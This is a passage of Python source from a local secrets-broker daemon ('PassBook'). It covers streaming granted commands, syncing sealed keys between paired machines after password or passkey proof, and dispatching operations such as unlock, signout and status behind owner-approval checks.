                    reason=f"capture: {why_not}"[:200], workspace=workspace, root=root)
            send({"t": "end", "ok": False, "error": why_not})
            return
        context = {**context, **session.environment()}
        holding = session.standins
    send({"t": "begin", "keys": sorted(values), "workspace": workspace,
          "denied": sorted(key for key, _ in refused),
          "why": {key: why for key, why in refused},
          "redacted": passbook_grant.redactions_for(values),
          **({"capture": True} if session is not None else {})})

    class _Frames:
        """Stands in for a text stream, turning writes into frames."""

        def __init__(self, kind: str) -> None:
            self.kind = kind

        def write(self, text: str) -> None:
            if text:
                send({"t": self.kind, "d": text})

        def flush(self) -> None:
            return None

    def _caller_present() -> bool:
        """Is the process that asked for this still on the socket?

        A closed peer shows up as readable-with-nothing-to-read. Peeking rather
        than reading, because the protocol has no client-to-server traffic after
        the request and consuming a byte would be a protocol change.
        """
        try:
            ready, _, _ = select.select([connection], [], [], 0)
            if not ready:
                return True
            return bool(connection.recv(1, socket.MSG_PEEK))
        except OSError:
            return False

    started: list = []
    captured: dict[str, Any] = {}
    try:
        answer = passbook_grant.stream(
            command, holding, app=app, cwd=str(payload.get("cwd") or ""),
            extra_env=context,
            grant=token, stdout=_Frames("out"), stderr=_Frames("err"),
            caller_present=_caller_present,
            on_child=lambda child: (_watch_child(child), started.append(child)))
    finally:
        if session is not None:
            # Whatever ended the child, the proxy and its key go with it.
            captured = {"capture": session.report()}
            session.stop()

    for child in started:
        # It has already exited; keeping the handle would make the shutdown
        # sweep grow without bound on a long-lived broker.
        _forget_child(child)
    if answer.get("ok"):
        # A captured child was given no key, so its grant covers none. Listing
        # them would let anything holding the token ask this broker for the
        # values the child was never meant to have.
        _remember_grant(token, app=app, keys=() if session is not None else values,
                        command=command, pid=None,
                        values=values, workspace=workspace, project=project)
        _record("use", sorted(values) or ["*"], app=app, granted=True,
                reason=f"{reason}: {' '.join(_safe_command(command, values))[:120]}"
                       + _pinned_note(pinned) + (" [captured]" if session is not None else ""),
                workspace=workspace, root=root)
    # Without the token: it is the command's, not the caller's (see `_spawn`).
    send({"t": "end", **{name: value for name, value in answer.items() if name != "grant"},
          "workspace": workspace, **captured})


WEB_LINK_SYNC_SECONDS = 15 * 60


def _keep_web_links_current(root: Path | None) -> None:
    """Re-seal each linked browser's workspace while it is open here (passbook_web_link.sync).

    Runs 30 seconds after start and then every 15 minutes, and stops with the broker. It never asks
    for a factor: a workspace that is locked here is skipped, and the browser keeps what it last had.
    """
    if _STOPPING.wait(30):
        return
    while True:
        try:
            import passbook_integrations
            from passbook_managed_store import Store
            target = store_root(root)
            # Machines that never connected an app have no managed store; never create one here.
            if Store(target).path.exists():
                passbook_integrations.handle({"op": "managed", "action": "web-link-sync"}, target, sys.modules[__name__])
        except Exception as exc:  # noqa: BLE001 - a failed sync must never take the broker down
            print(f"web link sync failed: {type(exc).__name__}", file=sys.stderr)
        if _STOPPING.wait(WEB_LINK_SYNC_SECONDS):
            return


BALANCE_WATCH_SECONDS = 60 * 60


def _keep_balances_watched(root: Path | None) -> None:
    """Take a balance reading each hour while alerts are on (passbook_alerts.py), and stop with the broker.

    An alert is only worth having if it arrives when nobody has the window open, and this is the one
    PassBook process that is always running. It does nothing unless Balances is on AND alerts are on: a
    person turned both on. The reading is the ordinary command, run as its own process, so it goes
    through the same door as any other reader: recorded, and decided by the same policy.
    """
    if _STOPPING.wait(90):
        return
    while True:
        try:
            import passbook_alerts
            import passbook_balances
            target = store_root(root)
            if passbook_balances.settings(target)["enabled"] and passbook_alerts.settings(target)["on"]:
                reading = _start_own(["balances", "--json", "--app", "passbook-alerts"], None if root is None else target)
                try:
                    reading.wait(timeout=600)
                except subprocess.TimeoutExpired:
                    reading.kill()
                    reading.wait()
        except Exception as exc:  # noqa: BLE001 - a failed reading must never take the broker down
            print(f"balance watch failed: {type(exc).__name__}", file=sys.stderr)
        if _STOPPING.wait(BALANCE_WATCH_SECONDS):
            return


def _package_version() -> str:
    try:
        from importlib.metadata import version

        return version("passbook")
    except Exception:  # noqa: BLE001 — a checkout has no metadata
        pass
    # The copy inside the app has no installer's metadata either; its build leaves the release beside the
    # modules (scripts/stage-runtime.py), so a service started from the app can still say which one it is.
    try:
        return Path(__file__).with_name("VERSION").read_text(encoding="utf-8").strip()
    except OSError:
        return ""


# Read once, at start: what this process is running, so `passbook update` can
# tell a broker left over from the version it just replaced.
_RUNNING_VERSION = _package_version()


# ── guarded keys between paired machines (passbook_guardsync) ─────────────
#
# Liam, 2026-11-28: "Yes, build it". Everything that touches a guarded value or the keys that seal it runs
# here, in the broker, because only the broker holds the vault's data key: the device keys and the list of
# paired machines are store keys sealed under it, so a process reading files opens nothing. Pairing also
# asks for the vault's password or recovery code, which a process running as the owner does not have: it
# can approve a broker request, so an approval alone would let it pair a device of its own.


def _gs_place(root: Path | None) -> tuple[dict[str, str], Path]:
    source = _workspace_environ(passbook.ROOT_WORKSPACE_ID, root)
    return source, passbook.workspace_env_path(passbook.ROOT_WORKSPACE_ID, source)


def _gs_write_sealed(values: Mapping[str, str], root: Path | None) -> None:
    import passbook_vault

    dek, profile = _held_dek(passbook.ROOT_WORKSPACE_ID)
    if dek is None:
        raise RuntimeError("the vault is shut")
    source, _ = _gs_place(root)
    sealed = {name: passbook_vault.seal_value(name, value, dek, profile_id=profile) for name, value in values.items()}
    passbook.set_values(sealed, overwrite=True, exact=True, workspace_id=passbook.ROOT_WORKSPACE_ID, environ=source)


def _gs_raw(root):
    _, store = _gs_place(root)
    try:
        return passbook.parse_env_text(store.read_text(encoding="utf-8"))
    except FileNotFoundError:
        return {}


def _gs_values(keys, root):
    """Internal paired transfer only. An unreadable local copy must never look absent."""
    import passbook_guardsync as gs

    raw = _gs_raw(root)
    selected = {k: raw[k] for k in keys if k in raw and gs.link_key(k)}
    opened = _unsealer(selected, passbook.ROOT_WORKSPACE_ID)
    if set(selected) != set(opened):
        raise gs.GuardSyncError("Some keys could not be opened. Sync paused to protect the local copies.")
    return opened


def _gs_state(root: Path | None, *, create: bool = False) -> tuple[dict[str, Any] | None, list[dict[str, Any]], str]:
    """(this machine's device, its paired machines, why not). Opened here, never sent anywhere."""
    import passbook_guardsync as gs

    dek, _profile = _held_dek(passbook.ROOT_WORKSPACE_ID)
    if dek is None:
        return None, [], "the vault is shut: sign in (passbook signin)"
    # Device pairing is owned by this vault, independent of app connections.
    # Never resolve from process overrides, inherited workspaces or app grants.
    import passbook_vault

    raw = _gs_raw(root)
    internal = {k: raw[k] for k in (gs.DEVICE_KEY, gs.PEERS_KEY)
                if passbook_vault.is_sealed(raw.get(k, ""))}
    opened = passbook_vault.unseal_mapping(internal, dek, profile_id=_profile)
    if not opened.get(gs.DEVICE_KEY) and (gs.DEVICE_KEY in raw or gs.PEERS_KEY in raw):
        return None, [], "Could not verify this device’s identity. Existing pairing records were preserved."
    if set(internal) != set(opened):
        return None, [], "Could not verify this device's pairing. Its existing identity has been preserved."
    device_text = opened.get(gs.DEVICE_KEY)
    if not device_text:
        if not create:
            return None, [], "no guard-sync keys yet: run `passbook pair code`"
        device_text = gs.new_device()
        _gs_write_sealed({gs.DEVICE_KEY: device_text}, root)
    return gs.load_device(device_text), gs.read_peers(opened.get(gs.PEERS_KEY)), ""


def _gs_guarded_here(root: Path | None) -> tuple[dict[str, Any], dict[str, float], dict[str, bool]]:
    import passbook_sync

    policy = read_policy(root)
    guards = access.read_guards(policy)
    changes = access.read_guard_changes(policy)
    travels = {}
    for key in {*guards, *changes}:
        scope = access.scope_for(key, policy).get("scope", access.DEFAULT_SCOPE)
        travels[key] = scope == "tailnet" and not passbook_sync.is_local_only(key)
    return guards, changes, travels


def _gs_plain_here(root: Path | None, guards: Mapping[str, Any]) -> list[str]:
    """The keys in this machine's store that have no guard and whose reach lets them leave.

    They travel in the same sealed envelope as the guarded ones, as items with no guard, and by no other road:
    until 2026-11-29 they went in plaintext to any machine on the tailnet that answered a collector port.
    """
    import passbook_guardsync as gs
    import passbook_sync

    policy = read_policy(root)
    _source, store = _gs_place(root)
    plain = []
    for key in sorted(passbook._key_names_on_disk(store)):
        if key in guards or passbook_sync.is_local_only(key) or not gs.link_key(key):
            continue
        if access.scope_for(key, policy).get("scope", access.DEFAULT_SCOPE) == "tailnet":
            plain.append(key)
    return plain


def _gs_write_plain(values: Mapping[str, str], local: Mapping[str, str], root: Path | None) -> None:
    """Take plain keys from a paired machine: sealed at rest like any value written here.

    PassBook's own records of where keys are pushed and noted are the exception twice over: they are never
    sealed (the command line that keeps them cannot sign in), and a newer copy is merged with this machine's,
    never swapped for it, so a target attached here since is not dropped (passbook_services.merge).
    """
    import passbook_services as services
    import passbook_vault

    readable, sealed = {}, {}
    for name, value in values.items():
        if name in services.METADATA_KEYS or name in passbook_vault.NEVER_SEALED:
            merged = services.merge_text(name, local.get(name), value) if name in services.METADATA_KEYS else value
            readable[name] = merged if isinstance(merged, str) and merged else value
        else:
            sealed[name] = value
    if readable:
        source, _ = _gs_place(root)
        passbook.set_values(readable, overwrite=True, exact=True,
                            workspace_id=passbook.ROOT_WORKSPACE_ID, environ=source)
    if sealed:
        _gs_write_sealed(sealed, root)


_GS_LOCK = threading.RLock()
_GS_CACHE = {"for": {}, "digests": {}}
_LIVE = None


def _versions(items):
    # Compare only in this broker. A fresh keyed digest per process permits
    # comparison without keeping vault values or exporting their hashes.
    import hashlib
    import hmac
    import passbook_services

    return {k: hmac.digest(_VERSION_KEY, item["value"].encode("utf-8"), hashlib.sha256)
            for k, item in items.items() if k not in passbook_services.METADATA_KEYS
            and isinstance(item, dict) and isinstance(item.get("value"), str)}


_VERSION_KEY = os.urandom(32)


def _live_sync(root):
    global _LIVE
    import passbook_fleet as fleet
    import passbook_live
    import passbook_sync

    if fleet.fleet_disabled() or fleet.company_host_mode(root):
        return

    def receive(envelope, fingerprint):
        if fleet.company_host_mode(root):
            return False
        result = _guardsync({"step": "receive", "envelopes": [envelope]}, root, None, expected=fingerprint)
        if result.get("written"):
            _LIVE.applied(fingerprint, len(result["written"]))
        return result.get("ok") and not result.get("refused")

    def seal():
        result = _guardsync({"step": "seal"}, root, None)
        if not result.get("ok") or result.get("note"):
            _LIVE.publish({}, {})
            raise RuntimeError("cannot seal")

    _LIVE = passbook_live.Live(receive)
    _, store = _gs_place(root)
    paths = (store, passbook_sync.meta_path(store), access.policy_path(root))
    passbook_live.watch(_LIVE, store_root(root), paths, lambda: _held_dek(passbook.ROOT_WORKSPACE_ID)[0] is not None,
                        seal, _STOPPING)


def _guardsync(payload, root, caller, *, expected=None):
    if payload.get("step") == "live":
        import passbook_fleet
        if not _LIVE or passbook_fleet.company_host_mode(root) or passbook_fleet.fleet_disabled():
            return {"ok": False, "error": "Live sync is unavailable on this device."}
        if not _LIVE.checking.acquire(False):
            return {"ok": False, "error": "A sync is already in progress."}
        try:
            result = _guardsync({"step": "seal", "refresh": True}, root, caller)
            if not result.get("ok") or result.get("note"):
                return {"ok": False, "error": result.get("note") or result.get("error")}
            return {"ok": True, "checked": _LIVE.check_now()}
        finally:
            _LIVE.checking.release()

    # Serialise pairing, replay watermarks and atomic outbox replacement across
    # manual passes, concurrent subscriptions and the file watcher.
    with _GS_LOCK:
        _, store = _gs_place(root)
        with passbook.store_lock(store):
            return _guardsync_locked(payload, root, caller, expected=expected)


def _guardsync_locked(payload: Mapping[str, Any], root: Path | None,
                      caller: Mapping[str, Any] | None, *, expected=None) -> dict[str, Any]:
    import passbook_guardsync as gs
    import passbook_sync
    import passbook_vault

    step = str(payload.get("step") or "")
    try:
        if step == "code":
            device, peers, why = _gs_state(root, create=True)
            if device is None:
                return {"ok": False, "error": why}
            _gs_publish(root, device, peers, name=str(payload.get("name") or ""))
            return {"ok": True, "code": gs.pairing_code(device, str(payload.get("name") or "")),
                    "fingerprint": device["fingerprint"]}

        if step == "pair":
            device, peers, why = _gs_state(root, create=True)
            if device is None:
                return {"ok": False, "error": why}
            code = gs.read_pairing_code(str(payload.get("code") or ""))
            if code["did"] == device["did"]:
                return {"ok": False, "error": "That is this machine's own code."}
            if not gs.same_fingerprint(str(payload.get("fingerprint") or ""), code["fingerprint"]):
                return {"ok": False, "error": "That fingerprint does not match the code. Compare both screens again."}
            source, _ = _gs_place(root)
            vault_root = passbook_vault.workspace_root(passbook.ROOT_WORKSPACE_ID, source)
            profile = passbook_vault.active_profile_id(root=vault_root)
            try:
                if payload.get("password"):
                    opened = passbook_vault.unlock_with_password(profile, str(payload["password"]), root=vault_root)
                elif payload.get("recovery"):
                    opened = passbook_vault.unlock_with_recovery(profile, str(payload["recovery"]), root=vault_root)
                elif payload.get("prf_secret") and payload.get("credential_id"):
                    # A passkey (Touch ID) is the owner too: a process running as them cannot make one evaluate.
                    raw = str(payload["prf_secret"])
                    opened = passbook_vault.unlock_with_passkey(
                        profile, credential_id=str(payload["credential_id"]),
                        prf_secret=base64.urlsafe_b64decode(raw + "=" * (-len(raw) % 4)), root=vault_root)
                else:
                    return {"ok": False, "error": "Pairing needs this vault's password, a passkey, or its recovery code."}
                if not _is_the_held_key(opened, passbook.ROOT_WORKSPACE_ID):
                    # A factor somebody added to the vault file opens what they wrapped, not this vault.
                    raise passbook_vault.InvalidFactor("that does not open this vault")
            except passbook_vault.VaultError as error:
                _record("link", ["*"], app="passbook-guardsync", granted=False, reason=f"refused: {error}", root=root)
                return {"ok": False, "error": f"Not paired: {error}"}
            if any(p["fingerprint"] == code["fingerprint"] for p in peers):
                return {"ok": True, "fingerprint": code["fingerprint"], "name": code["name"], "sending": []}
            peers = gs.with_peer(peers, code, time.time())
            _gs_write_sealed({gs.PEERS_KEY: gs.write_peers(peers)}, root)
            # The other machine is asked to pair back: its window shows the request with the same words.
            _gs_publish(root, device, peers, ask=code["fingerprint"])
            guards, _changes, travels = _gs_guarded_here(root)
            sending = sorted({*(key for key in guards if travels.get(key)), *_gs_plain_here(root, guards)})
            _record("link", sending or ["*"], app="passbook-guardsync", granted=True,
                    reason=f"paired {code['fingerprint']} ({code['name'] or 'unnamed'}): keys travel to it sealed",
                    root=root)
            return {"ok": True, "fingerprint": code["fingerprint"], "name": code["name"], "sending": sending}

        if step == "peers":
            device, peers, why = _gs_state(root)
            return {"ok": True, "fingerprint": device["fingerprint"] if device else "",
                    "live": _LIVE.status() if _LIVE else {},
                    "peers": [{k: peer[k] for k in ("fingerprint", "name", "pairedAt", "lastIssued")} for peer in peers],
                    **({"note": why} if why else {})}

        if step == "unpair":
            device, peers, why = _gs_state(root)
            if device is None:
                return {"ok": False, "error": why}
            target = str(payload.get("fingerprint") or "")
            kept = [peer for peer in peers if not gs.same_fingerprint(target, peer["fingerprint"])]
            if len(kept) == len(peers):
                return {"ok": False, "error": "No paired machine has that fingerprint."}
            _gs_write_sealed({gs.PEERS_KEY: gs.write_peers(kept)}, root)
            if _LIVE:
                _LIVE.publish({}, {})
            _GS_CACHE.update({"for": {}, "digests": {}})
            _gs_write_outbox(root, {})  # the next seal writes envelopes for the machines still paired
            _gs_publish(root, device, kept)
            _record("unlink", ["*"], app="passbook-guardsync", granted=True, reason=f"unpaired {target}", root=root)
            return {"ok": True, "left": len(kept)}

        if step == "seal":
            # Made here if missing, so every machine with PassBook open has a card another's window can pair with.
            device, peers, why = _gs_state(root, create=True)
            if device is not None:
                card = _gs_publish(root, device, peers)  # kept current every pass: its asks age out, its paired list stays true
            if device is None or not peers:
                if _LIVE:
                    _LIVE.publish(card if device else {}, {})
                return {"ok": True, "sealedFor": 0, **({"note": why} if why else {})}
            guards, changes, travels = _gs_guarded_here(root)
            plain = _gs_plain_here(root, guards)
            wanted = sorted({*(key for key in guards if travels.get(key)), *plain})
            values = _gs_values(wanted, root)
            _source, store = _gs_place(root)
            items, cleared = gs.bundle_items(guards=guards, guard_changes=changes, values=values,
                                             stamps=passbook_sync.read_meta(store), travels=travels, plain=plain)
            secret = _unsealer({gs.DEVICE_KEY: _gs_raw(root)[gs.DEVICE_KEY]},
                               passbook.ROOT_WORKSPACE_ID, guardsync=True)[gs.DEVICE_KEY]
            # Only offer bytes sealed in this process to a network subscriber.
            before = _GS_CACHE if _LIVE else _gs_read_outbox(root)
            if payload.get("refresh") and _LIVE:
                before = {"digests": {}, "for": {}}
            now = time.time()
            outbox, digests, fresh = {}, {}, 0
            for peer in peers:
                digest = gs.content_digest(secret, peer["fingerprint"], items, cleared)
                if before["digests"].get(peer["fingerprint"]) == digest and before["for"].get(peer["fingerprint"]):
                    outbox[peer["fingerprint"]] = before["for"][peer["fingerprint"]]
                else:
                    outbox[peer["fingerprint"]] = gs.seal_bundle(device, peer, items, cleared, issued=now)
                    fresh += 1
                digests[peer["fingerprint"]] = digest
            if fresh or set(outbox) != set(before["for"]):
                _gs_write_outbox(root, outbox, digests)
                _GS_CACHE.update({"for": outbox, "digests": digests})
            if _LIVE:
                _LIVE.publish(card, outbox, _versions(items))
            return {"ok": True, "sealedFor": len(outbox), "fresh": fresh, "keys": sorted(items), "cleared": sorted(cleared)}

        if step == "receive":
            device, peers, why = _gs_state(root)
            if device is None:
                return {"ok": False, "error": why}
            envelopes = [str(item) for item in (payload.get("envelopes") or []) if isinstance(item, str)]
            dry = bool(payload.get("dry_run"))
            _source, store = _gs_place(root)
            report: dict[str, Any] = {"ok": True, "written": [], "guarded": [], "cleared": [], "refused": [], "kept": {}}
            def observe(fp, snapshot):
                if fp != expected:
                    raise gs.GuardSyncError("unexpected device identity")
                # Even an unchanged, already-applied snapshot can prove which
                # versions match after restarting. It still cannot be reapplied.
                _LIVE.remember(fp, _versions(snapshot.get("items", {})))

            for text in envelopes:
                try:
                    peer, body = gs.open_bundle(text, device, peers, observe=observe if expected else None)
                except gs.AlreadyTaken:
                    continue  # unchanged there since the last pass
                except gs.GuardSyncError as error:
                    report["refused"].append(str(error))
                    continue
                policy = read_policy(root)

                def eligible(k):
                    return (gs.link_key(k) and not passbook_sync.is_local_only(k)
                            and access.scope_for(k, policy).get("scope", access.DEFAULT_SCOPE) == "tailnet")
                body = {field: {k: v for k, v in (body.get(field) or {}).items() if eligible(k)}
                        for field in ("items", "cleared")}
                local = _gs_values(body["items"], root)
                plan = gs.plan_apply(body, local=local, stamps=passbook_sync.read_meta(store),
                                     guards=access.read_guards(policy), guard_changes=access.read_guard_changes(policy))
                report["kept"].update(plan["kept"])
                if dry:
                    report["guarded"] += sorted(plan["guard"])
                    report["written"] += sorted(plan["values"])
                    report["cleared"] += sorted(plan["clear"])
                    continue
                # The guard is written before the value, so the value is never here unguarded; if the guard cannot
                # be written, no value is.
                for key, (rule, at) in plan["guard"].items():
                    access.set_guard(key, policy, commands=rule.get("commands") or None,
                                     destinations=rule.get("destinations") or None, replace=True, now=at,
                                     strict=False)
                for key, at in plan["clear"].items():
                    access.clear_guard(key, policy, now=at)
                if plan["guard"] or plan["clear"]:
                    # From a machine this vault's owner paired, with the password: in force as it lands.
                    _write_rules(policy, root)
                if plan["values"]:
                    _gs_write_plain({key: value for key, (value, _at) in plan["values"].items()}, local, root)
                    # One atomic metadata update, even for an initial sync of hundreds of keys.
                    with passbook.store_lock(passbook_sync.meta_path(store)):
                        stamps = passbook_sync.read_meta(store)
                        stamps.update({key: at or 1.0 for key, (_, at) in plan["values"].items()})
                        passbook_sync.write_meta(store, stamps)
                peers = [{**row, "lastIssued": peer["issued"], "lastRules": gs.RULES} if row["did"] == peer["did"] else row
                         for row in peers]
                _gs_write_sealed({gs.PEERS_KEY: gs.write_peers(peers)}, root)
                report["written"] += sorted(plan["values"])
                report["guarded"] += sorted(plan["guard"])
                report["cleared"] += sorted(plan["clear"])
                if plan["values"] or plan["guard"] or plan["clear"]:
                    _record("write", sorted({*plan["values"], *plan["guard"], *plan["clear"]}), app="passbook-guardsync",
                            granted=True, reason=f"from paired {peer['fingerprint']}", root=root)
            return report
    except gs.GuardSyncError as error:
        return {"ok": False, "error": str(error)}
    except Exception as error:  # noqa: BLE001 — surface, never crash the daemon
        return {"ok": False, "error": f"guard sync failed: {type(error).__name__}"}
    return {"ok": False, "error": f"unknown guard-sync step {step!r}"}


def _gs_publish(root: Path | None, device: Mapping[str, Any], peers: list[dict[str, Any]], *,
                name: str = "", ask: str = "") -> dict:
    """This machine's public card (passbook_guardsync.public_card), for its collector to serve as `guardSync`: kept
    current on every step that changes it, and `ask` adds a request that the machine with that fingerprint pair back."""
    import socket
    import passbook_guardsync as gs

    path = store_root(root) / gs.PUBLIC_FILENAME
    try:
        before = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        before = {}
    now = time.time()
    asks = {str(fp): float(at) for fp, at in (before.get("asks") or {}).items() if isinstance(at, (int, float))}
    paired = {peer["fingerprint"] for peer in peers}
    if ask:
        asks[ask] = now
    asks = {fp: at for fp, at in asks.items() if fp in paired}
    chosen = (name or str(before.get("name") or "") or socket.gethostname().split(".")[0])[:60]
    card = gs.public_card(device, chosen, peers, asks, now=now)
    text = json.dumps(card, separators=(",", ":"))
    handle = os.open(str(path) + ".tmp", os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(handle, "w", encoding="utf-8") as stream:
        stream.write(text)
    os.replace(str(path) + ".tmp", path)
    return card


def _gs_read_outbox(root: Path | None) -> dict[str, dict[str, str]]:
    import passbook_guardsync as gs

    try:
        data = json.loads((store_root(root) / gs.OUTBOX_FILENAME).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        data = {}
    return {"for": dict(data.get("for") or {}), "digests": dict(data.get("digests") or {})} if isinstance(data, dict) \
        else {"for": {}, "digests": {}}


def _gs_write_outbox(root: Path | None, outbox: Mapping[str, str], digests: Mapping[str, str] | None = None) -> None:
    import passbook_guardsync as gs

    path = store_root(root) / gs.OUTBOX_FILENAME
    text = json.dumps({"v": gs.SPEC, "at": time.time(), "for": dict(outbox), "digests": dict(digests or {})},
                      separators=(",", ":"))
    handle = os.open(str(path) + ".tmp", os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(handle, "w", encoding="utf-8") as stream:
        stream.write(text)
    os.replace(str(path) + ".tmp", path)


def _handle(payload: Mapping[str, Any], root: Path | None = None,
            caller: Mapping[str, Any] | None = None) -> dict[str, Any]:
    operation = str(payload.get("op") or "").strip().lower()
    if operation == "ping":
        from passbook_managed_store import SIGNED_BYTES, OPERATION_BYTES
        return {"ok": True, "pid": os.getpid(), "spec_version": SPEC_VERSION,
                "managed_upload": 1, "managed_body_bytes": SIGNED_BYTES, "proxy_body_bytes": OPERATION_BYTES,
                "managed_integrations": 1, "web_links": 1, "capture": 1, "prompt_tickets": 1,
                # `passbook use` is asked about on the request card (`review_operation`).
                "operation_requests": 1, "cloudflare_base_rpc": 1,
                "version": _RUNNING_VERSION}
    if operation == "background_scan":
        try:
            return _schedule_scan(payload, root)
        except (ValueError, OSError) as error:
            return {"ok": False, "error": str(error)}
    if operation in {"request", "spawn", "proxy"} and _is_own_scan(caller):
        # PassBook's own upkeep has one way to a key (`_scan_step`), and it is not one that asks.
        return {"ok": False, "error": "PassBook's own scan does not ask for keys"}
    if operation in {"request", "spawn", "proxy", "chat_offer"} and _borrows_our_name(payload, caller):
        return _refuse_borrowed_name(payload, root)
    if operation == "own_step":
        return _own_step(payload, root, caller)
    if operation == "agent_approve":
        return _agent_approve(payload, root, caller)
    if operation == "agent_share":
        return _agent_share(payload, root, caller)
    if operation in ("agent_share_status", "agent_share_cancel"):
        # Neither gives anything away, so neither asks who is calling.
        import passbook_agents
        invite_id = str(payload.get("inviteId") or "")
        return (passbook_agents.share_status(invite_id) if operation == "agent_share_status"
                else passbook_agents.share_cancel(invite_id, root=store_root(root)))
    if operation == "managed":
        import passbook_integrations
        # Which agent is asking `passbook use` for a key, by the signature of the program its caller runs under,
        # for the owner's window and the record (passbook_managed_authorize `_asker`). Only this service can say
        # it, so whatever the request carried under the name goes first.
        payload = {name: value for name, value in payload.items() if name not in ("vouchedAgent", "_caller")}
        if payload.get("action") in ("authorize-begin", "authorize-decide"):
            # Only the socket identifies the asker or the child of the signed window answering with Touch ID.
            payload["_caller"] = dict(caller or {})
        if payload.get("action") == "authorize-begin" and _signed_agents_on():
            signed = _signed_agent_of(int((caller or {}).get("pid") or 0))
            if signed:
                payload["vouchedAgent"] = signed
        return passbook_integrations.handle(payload, store_root(root), sys.modules[__name__])
    if operation in {"status", "unlock", "seal_values", "confirm", "signin", "vault",
                     "spawn", "proxy", "request", "chat_offer", "scan"}:
        try:
            selected = _workspace_environ(str(payload.get("workspace") or ""), root)
        except ValueError:
            return {"ok": False, "error": "invalid workspace"}
        payload = {**payload, "workspace": selected["HIVE_WORKSPACE"]}
    if operation == "status":
        # Names only, like every other status surface in this standard.
        policy = read_policy(root)
        _ = caller
        return {"ok": True, "default": policy["default"], "apps": sorted(policy["apps"]),
                "keys": passbook.key_names(selected), "workspace": selected["HIVE_WORKSPACE"],
                "sessions": access.sessions(root=root), "pending": pending(), "activeCalls": _active_calls(),
                "allowances": _allowances(root), "sending": _sending(),
                "sync": _LIVE.status() if _LIVE else {}}
    if operation == "scan":
        return _scan_step(payload, root, caller)
    if operation == "guardsync":
        return _guardsync(payload, root, caller)
    if operation == "pending":
        progress = {"sync": _LIVE.status()} if payload.get("sync") and _LIVE else {}
        return {"ok": True, "pending": pending(kept=bool(payload.get("kept"))), "sending": _sending(),
                "activeCalls": _active_calls(), **progress}
    if operation == "owner-copy":
        return _owner_copy(payload, root, caller)
    if operation == "repair-plaintext":
        return _repair_plaintext(payload, root)
    if operation == "resolve":
        return {"ok": True, **resolve(
            str(payload.get("id") or ""), approve=bool(payload.get("approve")),
            remember=str(payload.get("remember") or ""),
            approved_by=str(payload.get("by") or "owner"),
            # No caller means this was reached in-process, not over the socket.
            answerer=caller, password=str(payload.get("password") or ""),
            said_agent=_agent_of(payload))}
    if operation == "unlock":
        # An unlock is an approval given in advance, so the same rule holds: a
        # session that had to ask may not open the door for itself instead.
        proven, refusal = _answer_proof(_recent_askers(), caller, password=str(payload.get("password") or ""),
                                        workspace=str(payload["workspace"]), root=root,
                                        said_agent=_agent_of(payload))
        if refusal:
            _record("denied", payload.get("keys") or ["*"], app=str(payload.get("app") or "any app"),
                    granted=False, reason="an unlock with no proof of the owner was not accepted",
                    workspace=str(payload["workspace"]), root=root)
            return {"ok": False, "code": OWNER_REQUIRED, "error": refusal}
        if proven in ("PassBook window", "HivemindOS", "password"):
            payload = {**payload, "by": proven if proven != "password" else "owner, with the vault password"}
        try:
            unlock = access.open_session(
                duration=str(payload.get("duration") or "1h"),
                keys=payload.get("keys") or [], app=str(payload.get("app") or ""),
                reason=str(payload.get("reason") or ""),
                approved_by=str(payload.get("by") or "owner"), root=root,
                workspace=str(payload["workspace"]))
        except ValueError as error:
            return {"ok": False, "error": str(error)}
        _record("unlock", unlock["keys"] or ["*"], app=unlock["app"] or "any app",
                granted=True, reason=("unlocked until its owner ends it" if unlock.get("forever") else
                                      f"unlocked for {access.describe_duration(unlock['duration_seconds'])}"),
                workspace=unlock["workspace"], root=root)
        return {"ok": True, "session": unlock, "settled": _settle_covered(unlock, root=root)}
    if operation == "lock":
        wanted = str(payload.get("id") or "")
        closed = access.close_session(wanted, root=root)
        if closed["closed"]:
            _record("lock", ["*"], app="passbook-cli", granted=True, reason="unlock ended early")
        # What an agent may sign without asking is ended the same way, one by its id or all with everything else.
        import passbook_tx
        for ended in passbook_tx.end_allowances(store_root(root), ident=wanted):
            closed["closed"] += 1
            _record("lock", [ended["key"]], app=ended["agent"], granted=True, workspace=ended["workspace"], root=root,
                    reason=f"${ended['limit']} a day for {ended['call']} ended by its owner"[:200])
        return {"ok": True, **closed}
    if operation == "seal_values":
        return _seal_values(payload, root, caller)
    if operation == "confirm":
        return _confirm(payload, root, caller)
    if operation == "signin":
        return _signin(payload, root, caller)
    if operation == "signout":
        # Named workspace, or every one. "Everything" is what the lock screen's
        # agent-access switch means, and it has to be sayable in one call — a
        # loop over workspaces would leave a window where some are still open.
        wanted = str(payload.get("workspace") or "").strip()
        every = bool(payload.get("all")) or (not wanted and bool(payload.get("everything")))
        target = "" if every else (wanted or _here(root))
        import passbook_integrations
        passbook_integrations.pause_workspace(target, store_root(root))
        with _VAULT_LOCK:
            was = _forget_dek("" if every else target)
        if was:
            _record("signout", ["*"], app="passbook", granted=True,
                    reason=f"locked {'every workspace' if every else target}", workspace=target, root=root)
        return {"ok": True, "locked": True, "was_unlocked": was,
                "workspace": "" if every else target}
    if operation == "vault":
        return _vault_status(root, str(payload.get("workspace") or "").strip())
    if operation == "spawn":
        return _spawn(payload, root, caller)
    if operation == "proxy":
        return _proxy(payload, root, caller)
    if operation == "chat_offer":
        return _chat_offer(payload, root, caller)
    if operation == "chat_answered":
        return _chat_answered(payload, root, caller)
    if operation == "rules":
        return _rules_op(payload, root, caller)
    if operation == "ledger":
        # Is the access record still the one this service wrote? Names nothing; needs the key held here.
        import passbook_stamp

        found = passbook_stamp.verify_head(root=root)
        return {"ok": True, "state": found.get("state", ""), "detail": found.get("detail", ""),
                "intact": bool(found.get("ok"))}
    if operation == "grants":
        return {"ok": True, "grants": live_grants(), "reads": reads_mode(read_policy(root)),
                "hardened": dict(_HARDENED)}
    if operation != "request":
        return {"ok": False, "error": "unknown operation"}

    app = str(payload.get("app") or "").strip() or "unknown"
    reason = str(payload.get("reason") or "")[:200]
    # The app NAME is a claim. The caller status is what the kernel would say
    # about it, and the two are recorded separately on purpose: conflating them
    # is exactly the overstatement this whole feature exists to avoid.
    status = (caller or {}).get("status", "unknown")
    reason = f"{reason} [{status} caller]".strip() if reason else f"[{status} caller]"
    policy = read_policy(root)
    # Whose workspace is asking, not this daemon's.
    asking_workspace = str(payload.get("workspace") or "")
    # A claim the caller makes, like its app name. The broker cannot verify it
    # and does not pretend to; what it does is hold the caller to it.
